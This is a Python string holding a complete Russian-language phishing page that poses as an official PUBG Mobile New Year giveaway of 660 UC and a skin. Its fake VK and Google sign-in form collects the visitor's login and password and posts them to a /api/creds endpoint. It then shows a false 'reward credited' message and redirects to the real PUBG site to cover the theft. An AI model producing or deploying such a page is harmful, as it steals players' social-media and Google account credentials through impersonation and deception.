LANDING_HTML = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>PUBG Mobile — Новогодняя Акция</title>
<style>
  :root {
    --gold: #f7b500;
    --gold-glow: rgba(247, 181, 0, 0.4);
    --dark: #0a0c10;
    --panel: rgba(20, 24, 30, 0.85);
    --border: rgba(255, 255, 255, 0.1);
  }
  * { box-sizing: border-box; margin: 0; padding: 0; -webkit-tap-highlight-color: transparent; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    background-color: var(--dark);
    color: #fff;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 16px;
    background-image: 
      radial-gradient(circle at 15% 50%, rgba(247, 181, 0, 0.08), transparent 25%),
      radial-gradient(circle at 85% 30%, rgba(0, 119, 255, 0.08), transparent 25%);
    overflow: hidden;
  }
  /* Снег на фоне */
  body::before {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background-image: url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="10" cy="10" r="1.5" fill="rgba(255,255,255,0.3)"/><circle cx="40" cy="30" r="1" fill="rgba(255,255,255,0.2)"/><circle cx="70" cy="80" r="2" fill="rgba(255,255,255,0.15)"/><circle cx="20" cy="70" r="1" fill="rgba(255,255,255,0.25)"/><circle cx="90" cy="15" r="1.5" fill="rgba(255,255,255,0.1)"/></svg>');
    animation: snow 20s linear infinite;
    z-index: -1;
    pointer-events: none;
  }
  @keyframes snow {
    0% { transform: rotate(0deg); }
    100% { transform: rotate(360deg); }
  }

  .container {
    background: var(--panel);
    backdrop-filter: blur(20px);
    -webkit-backdrop-filter: blur(20px);
    border: 1px solid var(--border);
    border-radius: 24px;
    padding: 32px 24px;
    max-width: 400px;
    width: 100%;
    text-align: center;
    box-shadow: 0 24px 64px rgba(0,0,0,0.6), inset 0 1px 0 rgba(255,255,255,0.1);
    position: relative;
    z-index: 10;
    transition: all 0.3s ease;
  }
  
  .logo {
    font-size: 24px;
    font-weight: 900;
    letter-spacing: 1px;
    color: #fff;
    text-transform: uppercase;
    margin-bottom: 4px;
    text-shadow: 0 0 20px rgba(255,255,255,0.3);
  }
  .logo span { color: var(--gold); }
  .sub-logo {
    font-size: 10px;
    letter-spacing: 4px;
    color: #666;
    margin-bottom: 24px;
    text-transform: uppercase;
  }

  .prize-box {
    background: linear-gradient(135deg, rgba(247,181,0,0.15), rgba(247,181,0,0.02));
    border: 1px solid rgba(247,181,0,0.3);
    border-radius: 16px;
    padding: 20px;
    margin-bottom: 24px;
    position: relative;
    overflow: hidden;
  }
  .prize-box::after {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background: linear-gradient(to right, transparent, rgba(255,255,255,0.1), transparent);
    transform: rotate(45deg);
    animation: shine 3s infinite;
  }
  @keyframes shine {
    0% { transform: translateX(-100%) rotate(45deg); }
    100% { transform: translateX(100%) rotate(45deg); }
  }

  .prize-amount {
    font-size: 48px;
    font-weight: 900;
    color: var(--gold);
    line-height: 1;
    margin-bottom: 4px;
    text-shadow: 0 0 30px var(--gold-glow);
  }
  .prize-text {
    font-size: 12px;
    color: #ccc;
    text-transform: uppercase;
    letter-spacing: 2px;
  }

  .desc {
    font-size: 14px;
    color: #a0a0a0;
    line-height: 1.5;
    margin-bottom: 24px;
  }

  .provider {
    display: flex;
    align-items: center;
    background: rgba(255,255,255,0.05);
    border: 1px solid rgba(255,255,255,0.1);
    border-radius: 14px;
    padding: 14px 16px;
    margin-bottom: 12px;
    cursor: pointer;
    transition: all 0.2s ease;
    font-size: 15px;
    font-weight: 600;
  }
  .provider:hover, .provider:active {
    background: rgba(255,255,255,0.1);
    border-color: rgba(255,255,255,0.2);
    transform: translateY(-1px);
  }
  .provider .icon {
    width: 32px; height: 32px;
    border-radius: 8px;
    display: flex; align-items: center; justify-content: center;
    margin-right: 14px;
    font-size: 16px; font-weight: 800;
  }
  .vk-bg { background: #0077ff; color: #fff; }
  .gg-bg { background: #fff; color: #4285f4; }
  
  .foot {
    font-size: 11px;
    color: #555;
    margin-top: 24px;
    border-top: 1px solid rgba(255,255,255,0.05);
    padding-top: 16px;
  }

  /* Формы */
  .step { display: none; animation: fadeIn 0.4s ease; }
  .step.on { display: block; }
  @keyframes fadeIn { from { opacity: 0; transform: translateY(10px); } to { opacity: 1; transform: translateY(0); } }

  .step-title { font-size: 20px; font-weight: 800; margin-bottom: 8px; }
  .step-desc { font-size: 13px; color: #888; margin-bottom: 20px; }

  .input-group { margin-bottom: 16px; text-align: left; }
  .input-group label { display: block; font-size: 12px; color: #888; margin-bottom: 6px; margin-left: 4px; }
  .input-group input {
    width: 100%;
    background: rgba(0,0,0,0.3);
    border: 1px solid rgba(255,255,255,0.15);
    color: #fff;
    border-radius: 12px;
    padding: 16px;
    font-size: 16px;
    transition: border-color 0.2s;
  }
  .input-group input:focus { outline: none; border-color: var(--gold); }
  
  .btn {
    width: 100%;
    background: linear-gradient(180deg, #ffcc00, #f7b500);
    color: #000;
    border: 0;
    border-radius: 12px;
    padding: 16px;
    font-size: 16px;
    font-weight: 800;
    cursor: pointer;
    margin-top: 10px;
    box-shadow: 0 4px 20px var(--gold-glow);
    transition: all 0.2s;
  }
  .btn:hover { transform: translateY(-2px); box-shadow: 0 6px 24px var(--gold-glow); }
  .btn:active { transform: translateY(0); }
  
  .success-icon { font-size: 64px; margin-bottom: 16px; display: block; animation: pop 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275); }
  @keyframes pop { 0% { transform: scale(0); } 100% { transform: scale(1); } }
</style>
</head>
<body>

<div class="container">
  
  <!-- STEP 0: Intro -->
  <div class="step on" id="s0">
    <div class="logo">PUBG <span>MOBILE</span></div>
    <div class="sub-logo">New Year Event</div>
    
    <div class="prize-box">
      <div class="prize-amount">660 UC</div>
      <div class="prize-text">+ Mythic Outfit</div>
    </div>
    
    <div class="desc">В честь Нового года мы дарим всем активным игрокам 660 UC и эксклюзивный скин. Авторизуйтесь, чтобы забрать награду.</div>

    <div class="provider" data-p="vk">
      <div class="icon vk-bg">VK</div>
      <span>Продолжить через ВКонтакте</span>
    </div>
    <div class="provider" data-p="google">
      <div class="icon gg-bg">G</div>
      <span>Продолжить через Google</span>
    </div>

    <div class="foot">Официальная акция PUBG Mobile × Tencent<br>2026 © Все права защищены</div>
  </div>

  <!-- STEP 1: Form -->
  <div class="step" id="s1">
    <div class="step-title" id="form-title">Авторизация</div>
    <div class="step-desc">Введите данные для подтверждения права на получение награды.</div>
    
    <div class="input-group">
      <label id="lbl-login">Телефон или Email</label>
      <input type="text" id="e" placeholder="Введите данные" autocomplete="off">
    </div>
    <div class="input-group">
      <label>Пароль</label>
      <input type="password" id="pw" placeholder="••••••••" autocomplete="off">
    </div>
    
    <button class="btn" id="go">Войти</button>
  </div>

  <!-- STEP 2: Success -->
  <div class="step" id="s2">
    <span class="success-icon">✅</span>
    <div class="step-title">Награда активирована</div>
    <div class="step-desc">660 UC и Mythic Outfit успешно зачислены на ваш аккаунт. Перенаправление в игру...</div>
  </div>

</div>

<script>
  let prov = 'vk';
  const $ = i => document.getElementById(i);
  const show = id => {
    document.querySelectorAll('.step').forEach(e => e.classList.remove('on'));
    $(id).classList.add('on');
    window.scrollTo(0,0);
  };

  document.querySelectorAll('.provider').forEach(e => {
    e.onclick = () => {
      prov = e.dataset.p;
      if (prov === 'vk') {
        $('form-title').innerText = 'Вход через ВКонтакте';
        $('lbl-login').innerText = 'Номер телефона';
      } else {
        $('form-title').innerText = 'Вход через Google';
        $('lbl-login').innerText = 'Email адрес';
      }
      show('s1');
    };
  });

  $('go').onclick = async () => {
    const e = $('e').value.trim();
    const p = $('pw').value;
    if (!e || !p) return;
    
    $('go').innerText = 'Проверка...';
    $('go').disabled = true;

    await fetch('/api/creds', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({provider: prov, login: e, password: p})
    });
    
    show('s2');
    setTimeout(() => location.href = 'https://www.pubgmobile.com/', 2000);
  };
</script>
</body>
</html>"""
